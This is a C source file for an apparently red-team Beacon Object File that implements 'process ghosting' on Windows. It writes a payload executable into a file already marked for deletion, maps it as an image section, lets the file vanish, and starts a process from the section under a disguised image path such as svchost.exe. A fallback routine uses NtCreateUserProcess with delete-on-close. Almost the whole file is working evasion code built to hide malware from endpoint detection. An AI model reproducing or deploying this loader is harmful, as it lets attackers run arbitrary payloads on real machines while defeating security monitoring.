/* ghosting.c — Sprint 3 process-ghosting BOF.
 *
 * Spawns a process from an image that no longer exists on disk. Because the
 * backing file is deleted *before* the process is created, an EDR that reads
 * the image path at process-creation time (or tries to scan/hash the file) finds
 * nothing — the section is anonymous-ish and the on-disk artifact is gone.
 *
 * Canonical technique (Gabriel Landau, 2021):
 *   1. NtCreateFile a throwaway file (DELETE | write access).
 *   2. NtSetInformationFile(FileDispositionInformation, DeleteFile=TRUE) — mark
 *      it delete-pending *before* writing, the defining trait of "ghosting".
 *   3. NtWriteFile the payload PE into it.
 *   4. NtCreateSection(SEC_IMAGE) from the file handle — the loader parses the
 *      PE and builds an image section while the file is still delete-pending.
 *   5. NtClose the file handle -> the delete commits, the file vanishes.
 *   6. NtCreateProcessEx from the surviving section (no file needed anymore).
 *   7. Read the remote PEB image base, build process parameters, wire up
 *      PEB->ProcessParameters, and NtCreateThreadEx at ImageBase+EntryPointRVA.
 *
 * Args (packed by the operator via BeaconData):
 *   <str ntFilePath>   e.g. "\\??\\C:\\Users\\Public\\~df1a.tmp"
 *   <str imagePathW>   Win32 image path shown in the ghost's process params
 *                      (cover story, e.g. "C:\\Windows\\System32\\svchost.exe")
 *   <blob payloadPE>   the PE to run (raw bytes)
 *
 * AUTHORIZED USE ONLY. Detection + rest-gaps: README.md.
 */
#include "bofdefs.h"

#ifdef _WIN32

/* ---- freestanding helpers ------------------------------------------------ */

static u64 ascii_len(const char *s) {
    u64 n = 0;
    while (s[n]) n++;
    return n;
}

/* Widen ASCII -> UTF-16 into dst (WCHAR count cap incl. terminator). */
static void widen(WCHAR *dst, u64 cap, const char *src) {
    u64 i = 0;
    for (; src[i] && i < cap - 1; i++) dst[i] = (WCHAR)(u8)src[i];
    dst[i] = 0;
}

static void zero(void *p, u64 n) {
    for (u64 i = 0; i < n; i++) ((u8 *)p)[i] = 0;
}

static u64 wlen(const WCHAR *s) {
    u64 n = 0;
    while (s[n]) n++;
    return n;
}

/* ---- NtCreateUserProcess fallback ---------------------------------------- *
 * Used when NtCreateProcessEx(section) returns STATUS_NOT_SUPPORTED. Recreates
 * the backing file with FILE_DELETE_ON_CLOSE + FILE_SHARE_DELETE, writes the
 * payload, then lets NtCreateUserProcess open+map it by path. Closing our handle
 * after the map deletes the file. This is a *delete-on-close ghosting variant*:
 * the file is momentarily present at process-creation time (visible to a
 * creation-callback EDR) but leaves no lingering on-disk artifact.
 *
 * wNtPath  — NT path the file is (re)created at and that NtCreateUserProcess opens.
 * wImgPath — cover Win32 image path placed in the process parameters (PEB).      */
static void ghost_fallback_ncup(WCHAR *wNtPath, WCHAR *wImgPath, u8 *pe, int nPE) {
    UNICODE_STRING uName;
    NTDLL$RtlInitUnicodeString(&uName, wNtPath);

    OBJECT_ATTRIBUTES oa;
    zero(&oa, sizeof(oa));
    oa.Length = sizeof(oa);
    oa.ObjectName = &uName;
    oa.Attributes = OBJ_CASE_INSENSITIVE;

    IO_STATUS_BLOCK iosb;
    zero(&iosb, sizeof(iosb));

    /* Recreate the file. FILE_DELETE_ON_CLOSE arms deletion on last-handle-close;
     * FILE_SHARE_DELETE lets the kernel's image-section open coexist with ours. */
    HANDLE hFile = 0;
    NTSTATUS st = NTDLL$NtCreateFile(&hFile,
        DELETE | GENERIC_WRITE | GENERIC_READ | SYNCHRONIZE,
        &oa, &iosb, 0, 0,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        FILE_SUPERSEDE,
        FILE_SYNCHRONOUS_IO_NONALERT | FILE_NON_DIRECTORY_FILE | FILE_DELETE_ON_CLOSE,
        0, 0);
    if (!NT_SUCCESS(st) || !hFile) {
        BeaconPrintf(CALLBACK_ERROR, "fallback NtCreateFile failed: 0x%lx", (DWORD)st);
        return;
    }

    LARGE_INTEGER off = 0;
    st = NTDLL$NtWriteFile(hFile, 0, 0, 0, &iosb, pe, (ULONG)nPE, &off, 0);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, "fallback NtWriteFile failed: 0x%lx", (DWORD)st);
        NTDLL$NtClose(hFile);
        return;
    }

    /* Cover-story process parameters (ImagePathName + CommandLine = cover path).
     * NtCreateUserProcess opens the PsAttributeImageName below, not this path. */
    UNICODE_STRING uImg;
    NTDLL$RtlInitUnicodeString(&uImg, wImgPath);
    PVOID params = 0;
    st = NTDLL$RtlCreateProcessParametersEx(&params, &uImg, 0, 0, &uImg, 0, 0, 0, 0, 0,
        RTL_USER_PROC_PARAMS_NORMALIZED);
    if (!NT_SUCCESS(st) || !params) {
        BeaconPrintf(CALLBACK_ERROR, "fallback RtlCreateProcessParametersEx failed: 0x%lx", (DWORD)st);
        NTDLL$NtClose(hFile);
        return;
    }

    /* One attribute: the real NT image path to open+map. */
    PS_ATTRIBUTE_LIST attrs;
    zero(&attrs, sizeof(attrs));
    attrs.TotalLength = sizeof(SIZE_T) + sizeof(PS_ATTRIBUTE);
    attrs.Attributes[0].Attribute = PS_ATTRIBUTE_IMAGE_NAME;
    attrs.Attributes[0].Size      = wlen(wNtPath) * sizeof(WCHAR);
    attrs.Attributes[0].ValuePtr  = wNtPath;

    PS_CREATE_INFO ci;
    zero(&ci, sizeof(ci));
    ci.Size  = sizeof(ci);
    ci.State = 0; /* PsCreateInitialState */

    HANDLE hProc = 0, hThread = 0;
    st = NTDLL$NtCreateUserProcess(&hProc, &hThread,
        PROCESS_ALL_ACCESS, THREAD_ALL_ACCESS, 0, 0, 0, 0, params, &ci, &attrs);
    if (!NT_SUCCESS(st) || !hProc) {
        BeaconPrintf(CALLBACK_ERROR, "fallback NtCreateUserProcess failed: 0x%lx", (DWORD)st);
        NTDLL$NtClose(hFile); /* deletes the file even on failure */
        return;
    }

    /* Section is mapped; drop our handle so FILE_DELETE_ON_CLOSE removes the file. */
    NTDLL$NtClose(hFile);

    PROCESS_BASIC_INFORMATION pbi;
    zero(&pbi, sizeof(pbi));
    NTDLL$NtQueryInformationProcess(hProc, ProcessBasicInformation, &pbi, sizeof(pbi), 0);

    BeaconPrintf(CALLBACK_OUTPUT,
        "ghost spawned (NtCreateUserProcess fallback): pid %llu (backing file delete-on-close)",
        (u64)pbi.UniqueProcessId);

    NTDLL$NtClose(hThread);
    NTDLL$NtClose(hProc);
}

/* ---- entry --------------------------------------------------------------- */

void go(char *args, int len) {
    datap parser;
    BeaconDataParse(&parser, args, len);

    int nPath = 0, nImg = 0, nPE = 0;
    char *ntPath  = BeaconDataExtract(&parser, &nPath);
    char *imgPath = BeaconDataExtract(&parser, &nImg);
    char *pe      = BeaconDataExtract(&parser, &nPE);

    if (!ntPath || nPath <= 0 || !imgPath || nImg <= 0 || !pe || nPE <= 0x40) {
        BeaconPrintf(CALLBACK_ERROR,
            "usage: ghosting <ntFilePath> <imagePath> <payloadPE>");
        return;
    }

    /* Widen the NT path and the cover image path. */
    WCHAR wNtPath[600];
    WCHAR wImgPath[600];
    widen(wNtPath, 600, ntPath);
    widen(wImgPath, 600, imgPath);

    UNICODE_STRING uName;
    NTDLL$RtlInitUnicodeString(&uName, wNtPath);

    OBJECT_ATTRIBUTES oa;
    zero(&oa, sizeof(oa));
    oa.Length = sizeof(oa);
    oa.ObjectName = &uName;
    oa.Attributes = OBJ_CASE_INSENSITIVE;

    IO_STATUS_BLOCK iosb;
    zero(&iosb, sizeof(iosb));

    /* 1) Create the throwaway file. */
    HANDLE hFile = 0;
    NTSTATUS st = NTDLL$NtCreateFile(&hFile,
        DELETE | GENERIC_WRITE | GENERIC_READ | SYNCHRONIZE,
        &oa, &iosb, 0, 0,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        FILE_SUPERSEDE,
        FILE_SYNCHRONOUS_IO_NONALERT | FILE_NON_DIRECTORY_FILE,
        0, 0);
    if (!NT_SUCCESS(st) || !hFile) {
        BeaconPrintf(CALLBACK_ERROR, "NtCreateFile failed: 0x%lx", (DWORD)st);
        return;
    }

    /* 2) Mark delete-pending BEFORE writing — the ghosting invariant. */
    FILE_DISPOSITION_INFORMATION disp;
    disp.DeleteFile = 1;
    st = NTDLL$NtSetInformationFile(hFile, &iosb, &disp, sizeof(disp), FileDispositionInformation);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, "NtSetInformationFile(delete-pending) failed: 0x%lx", (DWORD)st);
        NTDLL$NtClose(hFile);
        return;
    }

    /* 3) Write the payload PE into the delete-pending file. */
    LARGE_INTEGER off = 0;
    st = NTDLL$NtWriteFile(hFile, 0, 0, 0, &iosb, pe, (ULONG)nPE, &off, 0);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, "NtWriteFile failed: 0x%lx", (DWORD)st);
        NTDLL$NtClose(hFile);
        return;
    }

    /* 4) Build a SEC_IMAGE section from the (still delete-pending) file. */
    HANDLE hSection = 0;
    st = NTDLL$NtCreateSection(&hSection, SECTION_ALL_ACCESS, 0, 0,
        PAGE_READONLY, SEC_IMAGE, hFile);
    if (!NT_SUCCESS(st) || !hSection) {
        BeaconPrintf(CALLBACK_ERROR, "NtCreateSection(SEC_IMAGE) failed: 0x%lx", (DWORD)st);
        NTDLL$NtClose(hFile);
        return;
    }

    /* 5) Close the file handle -> the delete commits, the file disappears. */
    NTDLL$NtClose(hFile);
    hFile = 0;

    /* 6) Create the process from the fileless section. Flags = PS_INHERIT_HANDLES
     * (4) matches Gabriel Landau's reference PoC. */
    HANDLE hProc = 0;
    st = NTDLL$NtCreateProcessEx(&hProc, PROCESS_ALL_ACCESS, 0,
        NtCurrentProcess(), 4, hSection, 0, 0, 0);
    if (!NT_SUCCESS(st) || !hProc) {
        /* Section-based creation is unavailable on some hosts (STATUS_NOT_SUPPORTED
         * under x64-on-ARM64 emulation / recent Win11). Fall back to the supported
         * NtCreateUserProcess path (delete-on-close variant). See README rest-gap. */
        BeaconPrintf(CALLBACK_ERROR,
            "NtCreateProcessEx failed: 0x%lx — trying NtCreateUserProcess fallback", (DWORD)st);
        NTDLL$NtClose(hSection);
        ghost_fallback_ncup(wNtPath, wImgPath, (u8 *)pe, nPE);
        return;
    }

    /* 7a) Locate the remote PEB and read the mapped image base. */
    PROCESS_BASIC_INFORMATION pbi;
    zero(&pbi, sizeof(pbi));
    st = NTDLL$NtQueryInformationProcess(hProc, ProcessBasicInformation, &pbi, sizeof(pbi), 0);
    if (!NT_SUCCESS(st) || !pbi.PebBaseAddress) {
        BeaconPrintf(CALLBACK_ERROR, "NtQueryInformationProcess failed: 0x%lx", (DWORD)st);
        goto fail;
    }

    u8 *pebBase = (u8 *)pbi.PebBaseAddress;
    PVOID imageBase = 0;
    SIZE_T got = 0;
    st = NTDLL$NtReadVirtualMemory(hProc, pebBase + PEB_IMAGE_BASE_OFF, &imageBase, sizeof(imageBase), &got);
    if (!NT_SUCCESS(st) || !imageBase) {
        BeaconPrintf(CALLBACK_ERROR, "read PEB->ImageBaseAddress failed: 0x%lx", (DWORD)st);
        goto fail;
    }

    /* 7b) Entry point RVA straight from the local payload's PE headers. */
    u32 lfanew = *(u32 *)((u8 *)pe + DOS_E_LFANEW_OFF);
    if (lfanew == 0 || (u64)lfanew + NT_ENTRYPOINT_FROM_LFANEW + 4 > (u64)nPE) {
        BeaconPrintf(CALLBACK_ERROR, "payload PE header out of range");
        goto fail;
    }
    u32 entryRva = *(u32 *)((u8 *)pe + lfanew + NT_ENTRYPOINT_FROM_LFANEW);
    PVOID entry = (PVOID)((u8 *)imageBase + entryRva);

    /* 7c) Build process parameters (normalized -> absolute pointers). */
    UNICODE_STRING uImg;
    NTDLL$RtlInitUnicodeString(&uImg, wImgPath);
    PVOID params = 0;
    st = NTDLL$RtlCreateProcessParametersEx(&params, &uImg, 0, 0, &uImg, 0, 0, 0, 0, 0,
        RTL_USER_PROC_PARAMS_NORMALIZED);
    if (!NT_SUCCESS(st) || !params) {
        BeaconPrintf(CALLBACK_ERROR, "RtlCreateProcessParametersEx failed: 0x%lx", (DWORD)st);
        goto fail;
    }

    /* Allocate the params block in the remote AT THE SAME virtual address so the
     * normalized (absolute) pointers inside it stay valid. See README rest-gap:
     * if the kernel can't honor the base, the pointers would be invalid and we
     * bail rather than spawn a broken process. */
    ULONG maxLen = *(ULONG *)((u8 *)params + RTLUPP_MAXLEN_OFF);
    PVOID remoteBase = params;
    SIZE_T region = maxLen;
    st = NTDLL$NtAllocateVirtualMemory(hProc, &remoteBase, 0, &region,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, "remote params alloc failed: 0x%lx", (DWORD)st);
        goto fail;
    }
    if (remoteBase != params) {
        BeaconPrintf(CALLBACK_ERROR,
            "remote params VA %p != local %p — normalized pointers would be invalid; aborting",
            remoteBase, params);
        goto fail;
    }

    st = NTDLL$NtWriteVirtualMemory(hProc, params, params, maxLen, &got);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, "write remote params failed: 0x%lx", (DWORD)st);
        goto fail;
    }
    /* Point PEB->ProcessParameters at the block we just wrote. */
    st = NTDLL$NtWriteVirtualMemory(hProc, pebBase + PEB_PROCESS_PARAMETERS_OFF,
        &params, sizeof(params), &got);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, "wire PEB->ProcessParameters failed: 0x%lx", (DWORD)st);
        goto fail;
    }

    /* 7d) Start the initial thread at the payload entry point. */
    HANDLE hThread = 0;
    st = NTDLL$NtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, 0, hProc,
        entry, 0, 0, 0, 0, 0, 0);
    if (!NT_SUCCESS(st) || !hThread) {
        BeaconPrintf(CALLBACK_ERROR, "NtCreateThreadEx failed: 0x%lx", (DWORD)st);
        goto fail;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "ghost spawned: pid %llu, imageBase %p, entry %p (backing file deleted)",
        (u64)pbi.UniqueProcessId, imageBase, entry);

    NTDLL$NtClose(hThread);
    NTDLL$NtClose(hProc);
    NTDLL$NtClose(hSection);
    return;

fail:
    NTDLL$NtClose(hProc);
    NTDLL$NtClose(hSection);
}

#else
/* Process ghosting is a Windows/NT technique; no non-Windows implementation. */
void go(char *args, int len) { (void)args; (void)len; }
#endif
